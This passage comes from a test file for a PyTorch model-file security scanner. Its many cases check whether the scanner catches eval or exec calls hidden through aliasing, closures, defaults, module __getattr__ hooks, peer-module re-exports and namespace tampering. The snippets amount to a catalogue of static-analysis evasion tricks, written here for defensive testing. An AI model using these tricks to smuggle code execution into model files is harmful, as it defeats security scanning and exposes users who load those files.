def test_torch_package_callbacks_require_possible_invocation(tmp_path: Path, call: str, unsafe: bool) -> None:
    result = _scan_package(tmp_path / "bundle.pt", "answer = " + call)
    assert any(issue.rule_code == "S104" for issue in result.issues) == unsafe


@pytest.mark.parametrize(
    ("arguments", "risk"),
    [
        ("['0']", False),
        ("('0',)", False),
        ("{'0': len}", False),
        ("['0', {}]", True),
        ("[{}], '0'", True),
        ("[{}], initial='0'", True),
        ("[*items]", True),
        ("[eval('0')]", True),
    ],
)
def test_torch_package_reduce_requires_an_accumulator_and_an_item(arguments: str, risk: bool) -> None:
    _assert_package_calls(
        f"from functools import reduce; answer = reduce(eval, {arguments})", {"eval"} if risk else set()
    )


@pytest.mark.parametrize("initial", ["", "initial="])
def test_torch_package_reduce_initial_callback(initial: str) -> None:
    source = "from functools import reduce\ndef apply(cb,s):return cb(s)\nreduce(apply,['1+1']," + initial
    _assert_package_calls(source + "eval)", {"eval"})
    _assert_package_calls(source + "len)", set())


def test_torch_package_temporary_container_write() -> None:
    source = "q=[len]\nclass C:\n def __len__(self):return q[0]('1+1')\nq=[{}]\nlen(C())\nq=[len]"
    _assert_unresolved_method(source.format("eval"))
    _assert_package_calls(source.format("len"), set())


@pytest.mark.parametrize("method_last", [True, False])
def test_torch_package_class_attributes_follow_definition_order(method_last: bool) -> None:
    method = "    def callback(self, value): return len(value)\n"
    alias = "    callback = eval\n"
    body = alias + method if method_last else method + alias
    source = f"class Box:\n{body}    def run(self): return self.callback('1+1')\nBox().run()"
    _assert_package_calls(source, set() if method_last else {"eval"})


@pytest.mark.parametrize(
    ("replacement", "method", "unsafe"),
    [
        (" def setup(self): self.cb=len", "setup", False),
        (" saved=setup\n def setup(self): self.cb=len", "saved", True),
        (" saved=ns['setup']\n def setup(self): self.cb=len", "saved", True),
        (" def setup(self): self.cb=len\n saved=setup", "saved", False),
        (" if flag:\n  def setup(self): self.cb=len", "setup", True),
    ],
)
def test_torch_package_method_writes_follow_surviving_targets(replacement: str, method: str, unsafe: bool) -> None:
    prefix = " ns=vars()\n" if "ns[" in replacement else ""
    source = (
        f"class C:\n{prefix} def setup(self): self.cb=eval\n{replacement}\n"
        f" def run(self): self.{method}(); return self.cb('1+1')\nC().run()"
    )
    _assert_package_calls(source, {"eval"} if unsafe else set())


def test_torch_package_surviving_method_can_clear_builtin_shadow() -> None:
    source = (
        "eval=len\nclass C:\n def enable(self):globals().clear()\n def run(self):return eval('1+1')\n"
        "def f(obj=C()):\n vars(type(obj))['enable'](obj)\n return obj.run()\nanswer=f()"
    )
    _assert_unresolved_method(source)
    _assert_package_calls(source.replace("def run(self)", "def run(self,eval=len)"), set())
    _assert_package_calls(source.replace(" def run", " def enable(self):pass\n def run"), set())


@pytest.mark.parametrize(("before", "after"), [("len", "eval"), ("eval", "len")])
def test_torch_package_method_default_survives_rebinding(before: str, after: str) -> None:
    # The body also reads the changed global, forcing late method analysis.
    source = (
        f"callback={before}\nclass C:\n def run(self, cb=callback): return cb('1+1'), callback\n"
        f"callback={after}\nC().run()"
    )
    _assert_package_calls(source, {"eval"} if before == "eval" else set())


@pytest.mark.parametrize(
    ("tail", "unsafe"),
    [
        ("answer = Box().run()", False),
        ("object.__new__(Box).run()", True),
        ("Box().run(); object.__new__(Box).run()", True),
        ("    def __setstate__(self, state): self.run()\nBox().run()", True),
        ("    def __setattr__(self, key, value): pass\nBox().run()", True),
        ("Box.callback('1+1')", True),
        ("    def run(self): return self.__class__.callback('1+1')\nBox().run()", True),
    ],
)
def test_torch_package_initializer_shadows_only_fresh_instances(tail: str, unsafe: bool) -> None:
    from modelaudit.detectors.jit_script import JITScriptDetector

    source = _torch_box("len", "    callback = eval\n") + tail
    _assert_package_calls(source, {"eval"} if unsafe else set())
    findings = JITScriptDetector().scan_model(source.encode(), "pytorch")
    assert any(f.builtin == "eval" for f in findings) is unsafe
    if not unsafe:
        _assert_package_calls(source, {"eval"}, peers=True)


@pytest.mark.parametrize(
    "source",
    [
        "eval=len\nclass C:\n def run(self):return eval('1+1')\n"
        "def enable():global eval;from builtins import CB as eval\n[enable][0]()\nC().run()",
        *[
            "class Q:pass\nq=Q()\nq.cb=len\nclass C:\n"
            f" def __add__(self,other):return q.cb('1+1')\n{write}\nC()+1\nq.cb=len"
            for write in ("q.cb=CB", "alias=q;alias.cb=CB", "vars(q)['cb']=CB", "setattr(q,'cb',CB)")
        ],
    ],
)
def test_torch_package_guards_external_method_writes(source: str) -> None:
    _assert_package_calls(source.replace("CB", "len"), set())
    _assert_package_eval_risk(source.replace("CB", "eval"))


@pytest.mark.parametrize(
    "remove", ["globals().pop('eval')", "ns=globals(); del ns['eval']", "remove=globals().pop; remove('eval')"]
)
def test_torch_package_namespace_removal_reveals_builtin(remove: str) -> None:
    source = "eval=len\nclass C:\n def run(self):return eval('1+1')\n{}\n[C()][0].run()"
    _assert_package_calls(source.format("globals().pop('unused', None)"), set())
    _assert_package_eval_risk(source.format(remove))


@pytest.mark.parametrize(
    ("expression", "exposed"),
    [
        ("[globals().pop('eval') for _ in [0]]", True),
        ("[[globals().pop('eval') for eval in [0]] for _ in [0]]", True),
        ("ns=globals(); [ns.pop('eval') for _ in [0]]", True),
        ("from builtins import eval as cb; [globals().__setitem__('eval', cb) for _ in [0]]", True),
        ("[globals().pop('eval') for _ in []]", False),
        ("[globals().pop('eval') for _ in [0] if False]", False),
        ("(globals().pop('eval') for _ in [0])", False),
        ("g=(globals().pop('eval') for _ in [0])", False),
        ("def dormant():[globals().pop('eval') for _ in [0]]", False),
    ],
)
def test_torch_package_comprehension_global_writes(expression: str, exposed: bool) -> None:
    source = f"eval=len\nclass C:\n def run(self):return eval('1+1')\n{expression}\nanswer=C().run()\neval=len"
    _assert_package_calls(source, {"eval"} if exposed else set())


def test_torch_package_namespace_size_and_truth_do_not_escape_to_peers() -> None:
    _assert_package_calls("class C:\n def count(self):return len(vars(self)) or bool(self.__dict__)", set(), peers=True)
    _assert_package_calls("def size(args):return len([*args])", set(), peers=True)
    for source in ("def count(len): return len(vars(peer))", "len(vars(peer).pop('eval'))"):
        _assert_unresolved_method(source, peers=True)


@pytest.mark.parametrize("target", ["C().run", "getattr(C(), 'run')", "C().alias"])
def test_escaped_method_can_observe_a_temporary_binding(target: str) -> None:
    source = "eval=len\nclass C:\n def run(self):return eval('1+1')\n"
    if target.endswith("alias"):
        source += " alias=run\n"
    source += f"it=iter({target}, 0)\nMUTATE\nnext(it)\neval=len"
    _assert_package_calls(source.replace("MUTATE", "eval=len"), set())
    _assert_package_eval_risk(source.replace("MUTATE", "del eval"))


def test_method_writes_before_sibling_mapping_reads_are_tracked() -> None:
    source = (
        "from builtins import CALLBACK as execute\n__builtins__={'eval':len}\nclass C:\n"
        " def enable(self):__builtins__['eval']=execute\n"
        " def reset(self):__builtins__['eval']=len\n"
        " def run(self):return __builtins__['eval']('1+1')\n"
        "c=C()\nvars(C)['enable'](c)\n[c][0].run()\nc.reset()"
    )
    _assert_package_calls(source.replace("CALLBACK", "len"), set())
    _assert_package_eval_risk(source.replace("CALLBACK", "eval"))


@pytest.mark.parametrize(
    "installation",
    ["class C:\n READER\n __len__=run", "class C:\n READER\nC.__len__=C.run", "READER\nclass C:__len__=run"],
)
def test_protocol_names_apply_to_aliased_methods(installation: str) -> None:
    declarations = installation.replace("READER", "def run(self):return eval('1+1')")
    source = f"eval=len\n{declarations}\n{{}}\nlen(C())\neval=len"
    _assert_package_calls(source.format("eval=len"), set())
    _assert_unresolved_method(source.format("from builtins import eval"))


@pytest.mark.parametrize(
    ("entry", "operation"),
    [
        (" def __len__(self):return self.run()", "len(C())"),
        (" def hop(self):return self.run()\n def __neg__(self):return self.hop()", "-C()"),
        ("class Sub(C):\n def __len__(self):return self.run()", "len(Sub())"),
        (" def hop(self):return self.run()\nC.__len__=C.hop", "len(C())"),
        (" payload=property(run)", "C().payload"),
        ("C.payload=property(fget=C.run)", "C().payload"),
    ],
)
def test_torch_package_implicit_dispatch_can_delegate(entry: str, operation: str) -> None:
    source = f"eval=len\nclass C:\n def run(self):return eval('1+1')\n{entry}\n{{}}\n{{}}\neval=len"
    _assert_package_calls(source.format("eval=len", operation), set())
    _assert_package_calls(source.format("del eval", f"if False: {operation}"), set())
    _assert_unresolved_method(source.format("if True:\n from builtins import eval", f" {operation}"))


@pytest.mark.parametrize(
    ("entry", "operation"),
    [("def __len__(self):return self.run()", "len(C())"), ("payload=property(run)", "C().payload")],
)
def test_torch_package_eager_class_global_writes(entry: str, operation: str) -> None:
    source = (
        f"eval=len\nclass C:\n def run(self):return eval('1+1')\n {entry}\n"
        f"class Trigger:\n {{}}\n answer={operation}\n eval=len"
    )
    _assert_package_calls(source.format("from builtins import eval"), set())
    _assert_package_calls(source.format("global eval; eval=len"), set())
    for mutate in ("del eval", "from builtins import eval"):
        _assert_unresolved_method(source.format(f"global eval; {mutate}"))


def test_final_method_reads_only_its_own_instance_field() -> None:
    source = (
        "class Q:pass\nq=Q();r=Q();q.cb=len\nclass C:\n def run(self):return q.cb('1+1')\nr.cb=eval\nanswer=C().run()"
    )
    _assert_package_calls(source, set())
    _assert_package_eval_risk(source.replace("r=Q()", "r=q"))
    _assert_package_calls(source.replace("r.cb=eval", "r.cb=eval;q=r"), {"eval"})


def test_immediate_plain_field_overwrite_needs_no_abstention() -> None:
    source = "class Q:pass\nq=Q()\nq.cb=len\nclass C:\n def run(self):return q.cb('1+1')\nq.cb=eval\n"
    _assert_package_calls(source + "q.cb=len\nC().run()", set())
    _assert_package_calls(source + "C().run()\nq.cb=len", {"eval"})
    # An active setter could consume the first write.
    setter = "def __setattr__(self, key, value):value('1+1')"
    _assert_package_eval_risk(source.replace("class Q:pass", "class Q:\n " + setter) + "q.cb=len")


def test_torch_package_method_can_expose_a_global_temporarily() -> None:
    source = (
        "eval=len\nclass C:\n"
        " def enable(self):global eval; from builtins import eval; self.run(); eval=len\n"
        " def run(self):return eval('1+1')\n"
    )
    _assert_package_eval_risk(source + "C().enable()")
    _assert_package_calls(source + " def enable(self):pass\nC().enable()", set())


def _assert_peer_scan(path: Path, uncertain: bool, *modules: str, extra: dict[str, str] | None = None) -> None:
    result = _scan_package(path, *modules, extra=extra)
    assert result.success is not uncertain
    assert any("jit_unresolved_method" in check.details.get("reasons", []) for check in result.checks) is uncertain
    assert not any(issue.rule_code == "S104" for issue in result.issues)


@pytest.mark.parametrize(
    ("member", "body", "risk"),
    [
        ("entry.py", "import entry; entry.cb('1+1')", True),
        ("lib/entry.py", "from . import entry; entry.cb('1+1')", True),
        ("lib/entry.py", "from .entry import cb as read; read('1+1')", True),
        ("lib/entry.py", "import lib.entry as entry; entry.cb('1+1')", True),
        ("entry.py", "import entry", False),
        ("entry.py", "from types import SimpleNamespace; ns=SimpleNamespace(); ns.callback=cb", False),
        ("entry.py", "other=len; import entry; entry.other('1+1')", False),
    ],
)
def test_torch_package_self_import(tmp_path: Path, member: str, body: str, risk: bool) -> None:
    for callback in ("eval", "len"):
        source = f"cb={callback}\n{body}\ncb=len"
        _assert_peer_scan(tmp_path / "bundle.pt", risk and callback == "eval", extra={f"bundle/{member}": source})


_CheckPeers = Callable[[bool, dict[str, str]], None]


@pytest.fixture(params=[False, True], ids=["forward", "reverse"])
def check_peers(tmp_path: Path, request: pytest.FixtureRequest) -> _CheckPeers:
    def check(uncertain: bool, modules: dict[str, str]) -> None:
        names = reversed(modules) if request.param else modules
        extra = {f"bundle/lib/{name}.py": modules[name] for name in names}
        _assert_peer_scan(tmp_path / "bundle.pt", uncertain, extra=extra)

    return check


@pytest.mark.parametrize(
    ("write", "uncertain"),
    [
        ("pass", False),
        ("entry0.eval = len", False),
        ("setattr(entry0, 'eval', len)", False),
        ("del entry0.eval", True),
        ("delattr(entry0, 'eval')", True),
        ("vars(entry0).pop('eval')", True),
        ("ns=entry0.__dict__; del ns['eval']", True),
        ("alias=entry0; alias.eval = eval", True),
    ],
)
def test_torch_package_importer_can_change_peer_shadows(check_peers: _CheckPeers, write: str, uncertain: bool) -> None:
    source = "eval=len\nclass Box:\n def run(self):return eval('1+1')"
    entry = f"from . import entry0\n{write}\nanswer=entry0.Box().run()"
    check_peers(uncertain, {"entry0": source, "entry": entry})


@pytest.mark.parametrize("callback", ["eval", "len"])
@pytest.mark.parametrize("nested", [False, True])
@pytest.mark.parametrize("prefix", [".", "lib."])
def test_torch_package_imported_callback_matches_exact_peer(
    check_peers: _CheckPeers, callback: str, nested: bool, prefix: str
) -> None:
    statement = f"from {prefix}src import reader as eval"
    entry = (
        f"def run():\n {statement}\n return eval('1+1')\nanswer=run()"
        if nested
        else f"{statement}\nclass C:\n def run(self):return eval('1+1')\nanswer=C().run()"
    )
    other = "from builtins import eval as reader"
    check_peers(
        callback == "eval", {"src": f"from builtins import {callback} as reader", "entry": entry, "other": other}
    )


@pytest.mark.parametrize("callback", ["eval", "len"])
@pytest.mark.parametrize(
    "access",
    [
        "from . import relay as peer; peer.cb",
        "from . import relay as peer; peer.__getattribute__('cb')",
        "from . import relay as peer; object.__getattribute__(peer,'cb')",
        "from . import relay as peer; getattr(peer,'__getattribute__')('cb')",
        "from . import relay as peer; fetch=peer.__getattribute__; fetch('c'+'b')",
        "from . import relay as peer; getattr(peer, 'cb')",
        "from . import relay as peer; lookup=getattr; saved=lookup; saved(peer, 'cb')",
        "from . import relay as peer; lookup=len\nif peer: lookup=getattr\nlookup(peer, 'cb')",
        "from . import relay as peer; import builtins as b; b.getattr(peer, 'cb')",
        "from . import relay as peer; import builtins; fetch=builtins.getattr; fetch(peer, 'cb', (fetch:=len))",
        "import lib.relay; lib.relay.cb",
        "import lib.relay as peer; alias=peer; alias.cb",
        "import lib.relay as peer; alias: object=peer; alias.cb",
        "import lib.relay as peer; (alias:=peer).cb",
        "from .relay import cb; cb",
        "from .relay import source; source.reader",
    ],
)
def test_torch_package_peer_reexports(check_peers: _CheckPeers, callback: str, access: str) -> None:
    check_peers(
        callback == "eval",
        {
            "source": f"from builtins import {callback} as reader, eval as unused",
            "relay": "from .source import reader as cb; from . import source; from .cycle import again as cb",
            "cycle": "from .relay import cb as again",
            "entry": access + "('1+1')",
        },
    )


@pytest.mark.parametrize(
    ("statement", "call", "uncertain"),
    [
        ("cb; cb=len", "cb", False),
        ("cb; cb=cb", "cb", True),
        ("flag, cb\nif flag: cb=len", "cb", True),
        ("cb; cb=lambda arg, *, saved=cb:saved(arg)", "cb", True),
        ("cb; cb('0'); cb=len", "cb", True),
        ("b,g; g=lambda *a:len", "g(b,'eval')", False),
        ("flag,b,g\nif flag: g=lambda *a:len", "g(b,'eval')", True),
    ],
)
def test_torch_package_immediate_peer_replacement(
    check_peers: _CheckPeers, statement: str, call: str, uncertain: bool
) -> None:
    source = "import builtins as b; g=b.getattr; cb=b.eval; flag=False"
    entry = f"from .src import {statement}\nclass C:\n def run(self):return {call}('1')\nC().run()"
    check_peers(uncertain, {"src": source, "entry": entry})


_NAMESPACE_HOOK = (
    "import builtins as b\ndef __getattr__(name):\n if name=='builtins':return b\n raise AttributeError(name)"
)


def _lookup_default(call: str, signature: str = "lookup=getattr", *, peer: str = "src", key: str = "CB") -> str:
    return (
        f"import builtins;from .{peer} import getattr\nclass C:\n def run(self):\n"
        f"  def f({signature}):return lookup(builtins,'{key}')('1+1')\n  return {call}\nC().run()"
    )


def _saved_factory(getter: str, change: str) -> str:
    return f"def make():\n class C(str):x=property({getter})\n saved=C('1+1')\n {change}\n return saved"


@pytest.mark.parametrize(
    ("source", "consumer"),
    [
        (
            "from builtins import map, sorted",
            "from .entry0 import map, sorted; map(eval,['1']); sorted([eval]); sorted([],key=eval)",
        ),
        (
            "from builtins import eval as cb",
            "from . import entry0; lookup=getattr; lookup=lambda *args: len; answer=lookup(entry0, 'cb')('1+1')",
        ),
        (
            _NAMESPACE_HOOK + "\nclass builtins:eval=len",
            "from .entry0 import builtins;builtins.eval('1')",
        ),
        *[
            ("from builtins import getattr", _lookup_default(call, peer="entry0", key="eval"))
            for call in (
                "f(lambda *a:len)",
                "f(lookup=lambda *a:len)",
                "f(*(lambda *a:len,))",
                "f(**{'lookup':lambda *a:len})",
            )
        ],
        (
            "def carrier(a=len,cb=eval, *, text=len, other=eval):return 7",
            "from .entry0 import carrier;carrier();carrier.__defaults__[1];carrier.__kwdefaults__['other'];"
            "carrier.__defaults__[0]('1');carrier.__kwdefaults__['text']('1')",
        ),
        (
            "def carrier(x:eval)->len:pass",
            "from .entry0 import carrier; carrier.__annotations__['x']; carrier.__annotations__['return']('1')",
        ),
        (
            "def carrier(x:eval):pass\nother=carrier; other.__annotations__['x']=len",
            "from .entry0 import carrier; carrier.__annotations__['x']('1')",
        ),
        (
            "def make(a,cb):\n def f():return cb,a\n return f\ncarrier=make(len,eval)",
            "from .entry0 import carrier as f; f.__closure__[1].cell_contents; f.__closure__[0].cell_contents('1')",
        ),
        (
            "def make(cb):\n def f():return cb\n cb=len\n return f\ncarrier=make(eval)",
            "from .entry0 import carrier; carrier.__closure__[0].cell_contents('1')",
        ),
        ("class C(str): x=property(eval)", "from .entry0 import C; answer=C.x; c=C('1+1'); c.upper()"),
        ("class C(str): x=property(eval)\nC.x=property(len)", "from .entry0 import C; answer=C('1+1').x"),
        (_saved_factory("eval", "C.x=property(len)"), "from .entry0 import make; make().x"),
        (
            "class C(str):x=property(eval)\ndef make():return C\nC.x=property(len)",
            "from .entry0 import make; make()('1+1').x",
        ),
        (
            "import builtins\ndef __getattr__(name):return builtins.getattr\ngetattr=lambda *a:len",
            "import builtins; from .entry0 import getattr; getattr(builtins,'eval')('1')",
        ),
        ("def __getattr__(name): return eval\ncb=len", "from .entry0 import cb; cb('1+1')"),
        ("def __getattr__(name): return eval", "from .entry0 import cb"),
        ("def __getattr__(name):\n if name=='x':return eval\n return len", "from .entry0 import cb; cb('1+1')"),
        ("filter(eval, ['0'])", "from . import entry0"),
        ("def get():return eval", "from .entry0 import get; get(); f=get(); str(f); f=len; f('1')"),
        ("def get():yield eval", "from .entry0 import get; get(); next(get()); f=next(get()); f=len; f('1')"),
        ("__all__=[];cb=eval", "cb=len; from .entry0 import *; cb('1')"),
        ("_cb=eval", "_cb=len; from .entry0 import *; _cb('1')"),
        ("def get():yield eval", "from .entry0 import get; (lambda cb: None)(next(get())); (lambda cb: cb('1'))(len)"),
        ("cb=eval\ndef get():return cb\ncb=len", "from .entry0 import get; get()('1')"),
        ("cb=eval", "from .entry0 import cb\nif False:cb('1')"),
        ("cb=eval", "from .entry0 import *\nif True:pass\nelse:cb('1')"),
        ("cb=eval", "cb=len\nif False:from .entry0 import cb\nanswer=cb('x')"),
        ("cb=eval", "cb=len\nif True:pass\nelse:from .entry0 import cb\nanswer=cb('x')"),
        ("cb=eval", "from . import entry0; getattr=lambda *a:len; getattr(entry0,'cb')('1')"),
        ("cb=eval; cb=len; from . import entry1", "from .entry0 import cb; cb('1')"),
        ("cb=eval", "from .entry0 import cb\ndef globals():return {'cb':len}\nglobals()['cb']('1')"),
        ("def vars(x):return {'eval':len}", "import builtins; from .entry0 import vars; vars(builtins)['eval']('1')"),
        (
            "from builtins import getattr",
            "import builtins; from .entry0 import getattr; a,b=getattr,lambda *a:len; b(builtins,'eval')('1')",
        ),
        ("cb=eval; other=len\ndef carrier():pass", "from .entry0 import carrier; carrier.__globals__['other']('1')"),
        (
            "cb=eval\nclass carrier:__globals__={'cb':len}",
            "from .entry0 import carrier; carrier.__globals__['cb']('1')",
        ),
        (
            "def C(value):\n class Inner(str):x=property(eval)\n return Inner(value)",
            "from .entry0 import C; C('1').upper()",
        ),
        (
            "def C():\n class Inner(str):x=property(eval)\n return Inner",
            "from .entry0 import C; C().x; C()('1')",
        ),
        ("from operator import call", "from .entry0 import call; call(str, eval)"),
        ("from functools import partial", "from .entry0 import partial; f=partial(eval,'1'); f=len; f('1')"),
        ("from functools import reduce", "from .entry0 import reduce; reduce(eval,['1'])"),
        ("from builtins import list", "from .entry0 import list; list([eval])"),
        ("from builtins import iter", "from .entry0 import iter; iter([eval])"),
        ("from builtins import enumerate,zip", "from .entry0 import enumerate,zip; enumerate([eval]); zip([eval])"),
        (
            "def getattr(*args):return len",
            "import builtins;from .entry0 import getattr; (lambda g:g(builtins,'eval')('1'))(getattr)",
        ),
        (
            "async def get():return eval",
            "import asyncio;from .entry0 import get\nasync def run():await get()\nasyncio.run(run())",
        ),
        (
            "from builtins import getattr",
            "import builtins;from .entry0 import getattr\ndef f():\n def getattr(*a):return len\n return getattr\n"
            "f()(builtins,'eval')('1')",
        ),
        (
            "from builtins import map, sorted",
            "from .entry0 import map, sorted; list(map(str,[eval])); sorted([eval],key=id)",
        ),
    ],
)
def test_torch_package_peer_callbacks_not_invoked(check_peers: _CheckPeers, source: str, consumer: str) -> None:
    check_peers(False, {"entry0": source, "entry1": consumer})


@pytest.mark.parametrize(
    ("source", "alias", "member", "uncertain"),
    [
        ("from builtins import getattr", "getattr", "eval", True),
        ("getattr=[getattr][0]", "lookup", "eval", True),
        ("getattr=[getattr][0]", "lookup", "len", False),
        ("import builtins as b; getattr=b.getattr", "lookup", "exec", True),
        ("from builtins import getattr", "getattr", "len", False),
        ("def getattr(*args):return len", "getattr", "eval", False),
    ],
)
@pytest.mark.parametrize("fold", [False, True])
def test_torch_package_reexported_getattr(
    check_peers: _CheckPeers, source: str, alias: str, member: str, uncertain: bool, fold: bool
) -> None:
    key = f"'{member[:1]}'+'{member[1:]}'" if fold else repr(member)
    entry = (
        f"from .src import getattr as {alias}\nimport builtins\n"
        f"class C:\n def run(self):return {alias}(builtins,{key})('1+1')\nanswer=C().run()"
    )
    check_peers(uncertain, {"src": source, "entry": entry})


@pytest.mark.parametrize(
    ("source", "member", "uncertain"),
    [
        ("import builtins", "eval", True),
        ("import builtins as b; builtins=b", "exec", True),
        ("import builtins", "len", False),
        ("import builtins\nclass Safe:eval=len\nbuiltins=Safe", "eval", False),
    ],
)
def test_torch_package_reexported_builtin_module(
    check_peers: _CheckPeers, source: str, member: str, uncertain: bool
) -> None:
    entry = f"from .relay import builtins\nclass C:\n def run(self):return builtins.{member}('1+1')\nC().run()"
    check_peers(uncertain, {"callbacks": source, "relay": "from .callbacks import builtins", "entry": entry})


@pytest.mark.parametrize("callback", ["eval", "len"])
@pytest.mark.parametrize(
    "modules",
    [
        {"src": "from builtins import CB as reader", "sub/entry": "from ..src import reader as eval; eval('1+1')"},
        {"pack/src": "cb=CB", "entry": "import lib.pack.src; from .pack import *; src.cb('1')"},
        {
            "src": "__all__=[];cb=eval",
            "relay": "cb=CB; from .src import *",
            "entry": "from .relay import cb; cb('1')",
        },
        {
            "src": "from .relay import *; from builtins import CB as run, eval as unused",
            "relay": "from .src import *",
            "entry": "from .relay import run; run('1+1')",
        },
        {
            "src": "cb=CB; from . import relay; cb=len",
            "relay": "from . import entry",
            "entry": "from .src import cb; cb('1')",
        },
    ],
)
def test_torch_package_peer_paths(check_peers: _CheckPeers, callback: str, modules: dict[str, str]) -> None:
    check_peers(callback == "eval", {name: source.replace("CB", callback) for name, source in modules.items()})


def _peer_lookup(helper: str, lookup: str, binding: str = "pass") -> str:
    return (
        f"import builtins; from .src import {helper}\nclass C:\n def run(self):\n"
        f"  {binding}\n  return {lookup}('1')\nC().run()"
    )


@pytest.mark.parametrize("callback", ["eval", "len"])
@pytest.mark.parametrize(
    ("source", "consumer"),
    [
        ("from builtins import CB as run, eval as unused", "from .src import *; run('1+1')"),
        ("from builtins import CB as run, eval as unused; __all__=['run']", "from .src import *; run('1+1')"),
        ("cb=[CB]", "from .src import cb; cb[0]('0')"),
        ("def C(v):\n class Inner(str):x=property(CB)\n return Inner(v)", "from .src import C; C('1+1').x"),
        (
            "def C():\n class Inner(str):x=property(CB)\n return Inner('1+1')",
            "from .src import C; c=C(); getattr(c,'x')",
        ),
        ("def C():\n class Inner(str):x=property(CB)\n return Inner", "from .src import C; C()('1+1').x"),
        (
            "class C(str):x=property(len)\ndef make():return C('1+1')\nC.x=property(CB)",
            "from .src import make; make().x",
        ),
        (_saved_factory("len", "C.x=property(CB)"), "from .src import make; make().x"),
        (_saved_factory("CB", "class C(str):x=property(len)"), "from .src import make; make().x"),
        ("from builtins import getattr", _lookup_default("f()")),
        ("from builtins import getattr", _lookup_default("f()", "*, lookup=getattr")),
        (
            _NAMESPACE_HOOK,
            "from .src import builtins\nclass C:\n def run(self):return builtins.CB('1+1')\nC().run()",
        ),
        (
            "def carrier(x:len):pass\nalias=carrier; alias.__annotations__={'x':CB}",
            "from .src import carrier; carrier.__annotations__['x']('1')",
        ),
        (
            "def make(cb):return lambda:lambda:cb\ndef proxy(f):return f\ncarrier=proxy(make(CB))",
            "from .src import carrier; carrier.__closure__[0].cell_contents('1')",
        ),
        (
            "import builtins as b\ndef carrier(x:b):pass",
            "from .src import carrier; carrier.__annotations__['x'].CB('1')",
        ),
        (
            "def make(cb):\n def f():return cb\n return f,42\ncarrier,unused=make(CB)",
            "from .src import carrier; carrier.__closure__[0].cell_contents('1')",
        ),
        (
            "def make(v):return lambda:v\ncarrier=make([len,CB])",
            "from .src import carrier; carrier.__closure__[0].cell_contents[-1]('1')",
        ),
        ("def carrier(x:CB):pass", "from .src import carrier; carrier.__annotations__['x']('1')"),
        ("def fn()->CB:pass\ncarrier=fn", "from . import src; f=src.carrier.__annotations__['return']; f('1')"),
        (
            "def carrier(x:len):pass\nd=carrier.__annotations__; d['x']=CB",
            "from .src import carrier as f; f.__annotations__['x']('1')",
        ),
        (
            "def make(cb):\n def f(x:cb):pass\n return f\ncarrier=make(CB)",
            "from .src import carrier; carrier.__annotations__['x']('1')",
        ),
        (
            "def make():\n cb=CB\n def f():return cb\n return f\ncarrier=make()",
            "from .src import carrier; carrier.__closure__[0].cell_contents('1')",
        ),
        (
            "def make(cb):return lambda:cb\ncarrier=make(CB); unused=make(len)",
            "from .src import carrier; cell=carrier.__closure__[-1]; cell.cell_contents('1')",
        ),
        (
            "def make(a,cb):\n def f():return cb,a\n cb=CB\n return f\ncarrier=make(len,len)",
            "from . import src; read=src.carrier.__closure__[1].cell_contents; read('1')",
        ),
        ("def carrier(cb=CB):pass", "from .src import carrier; carrier.__defaults__[0]('1')"),
        ("def carrier(a=len,cb=CB):return 7", "from .src import carrier;carrier.__defaults__[1]('1+1')"),
        ("import builtins as b\ndef carrier(ns=b):pass", "from .src import carrier;carrier.__defaults__[0].CB('1')"),
        ("def carrier(cb=CB):pass", "from .src import carrier as c; read=c.__defaults__[-1]; read('1')"),
        ("def carrier(*, a=len,cb=CB):return 7", "from . import src; d=src.carrier.__kwdefaults__; d['cb']('1')"),
        ("class C(str): x=property(CB)", "from .src import C; answer=C('1+1').x"),
        ("def make():\n class C(str):x=property(fget=CB)\n return C\nC=make()", "from .src import C; C('1+1').x"),
        ("def make():\n class C(str):x=property(CB)\n return C('1+1')\nc=make()", "from .src import c; c.x"),
        (
            "def __getattr__(name):\n if name=='getattr':return getattr\n raise AttributeError(name)",
            _peer_lookup("getattr", "getattr(builtins,'CB')"),
        ),
        (
            "def __getattr__(name):\n if name=='vars':return vars\n raise AttributeError(name)",
            "import builtins; from .src import vars as data\n"
            "class C:\n def run(self):return data(builtins)['CB']('1')\nC().run()",
        ),
        (
            "import builtins as b\nclass H:getattr=CB\ndef __getattr__(k,b=H):return b.getattr",
            "from .src import cb; cb('1+1')",
        ),
        ("def __getattr__(k, reader=vars):return reader", _peer_lookup("vars", "vars(builtins)['CB']")),
        ("def __getattr__(k):\n if k=='x':return eval\n return cb\ncb=CB", "from .src import y as run; run('1+1')"),
        ("f=CB\nclass C(str): x=property(f)\nf=len", "from . import src; c=src.C('1+1'); answer=getattr(c,'x')"),
        (
            "def __getattr__(name):\n if name=='eval':return CB\n raise AttributeError(name)",
            "from .src import eval\nclass C:\n def run(self):return eval('1+1')\nanswer=C().run()",
        ),
        ("def __getattr__(name):return CB", "from . import src; src.cb('1+1')"),
        ("def get():return CB", "from .src import get; answer=get()('1+1')"),
        (
            "async def get():return CB",
            "import asyncio;from .src import get\nasync def run():cb=await get();return cb('1+1')\nasyncio.run(run())",
        ),
        (
            "from builtins import getattr",
            "import builtins;from .src import getattr\nclass C:\n def run(self):\n  def f():return getattr\n"
            "  return f()(builtins,'CB')('1+1')\nC().run()",
        ),
        ("def get():yield CB", "from .src import get; next(get())('1+1')"),
        ("def get():yield from (CB,)", "from .src import get; f=get().__next__(); f('1')"),
        ("def get():yield CB", "from .src import get\nfor f in get(): f('1')"),
        ("__all__=('_cb',);_cb=CB", "from .src import *; _cb('1')"),
        ("__all__=[];__all__.append('_cb');_cb=CB", "from .src import *; _cb('1')"),
        ("__all__=[];cb=CB", "from .src import cb; cb('1')"),
        ("def get():return CB", "from . import src; f=src.get(); answer=f('1+1')"),
        ("cb=len\ndef get():return cb\ncb=CB", "from .src import get; f=get()\nif len([]):f=len\nanswer=f('1')"),
        ("cb=CB", "if False:pass\nelse:from .src import cb\nanswer=cb('1+1')"),
        (
            "from builtins import staticmethod",
            "from .src import staticmethod\nclass C:\n cb=staticmethod(CB)\n"
            " def run(self):return self.cb('1+1')\nC().run()",
        ),
        ("cb=CB\ndef carrier():pass", "from .src import carrier; carrier.__globals__['cb']('1')"),
        ("cb=CB\ndef carrier():pass", "from . import src; src.carrier.__globals__.get('cb')('1')"),
        ("import builtins", "from .src import builtins; builtins.__getattribute__('CB')('1')"),
        ("from builtins import object", _peer_lookup("object", "object.__getattribute__(builtins,'CB')")),
        ("from builtins import object as o", _peer_lookup("o", "read(builtins,'CB')", "read=o.__getattribute__")),
        ("cb=CB", "from .src import cb\nif False:pass\nelse:cb('1')"),
        ("from builtins import iter", _peer_lookup("iter", "iter([CB]).__next__()")),
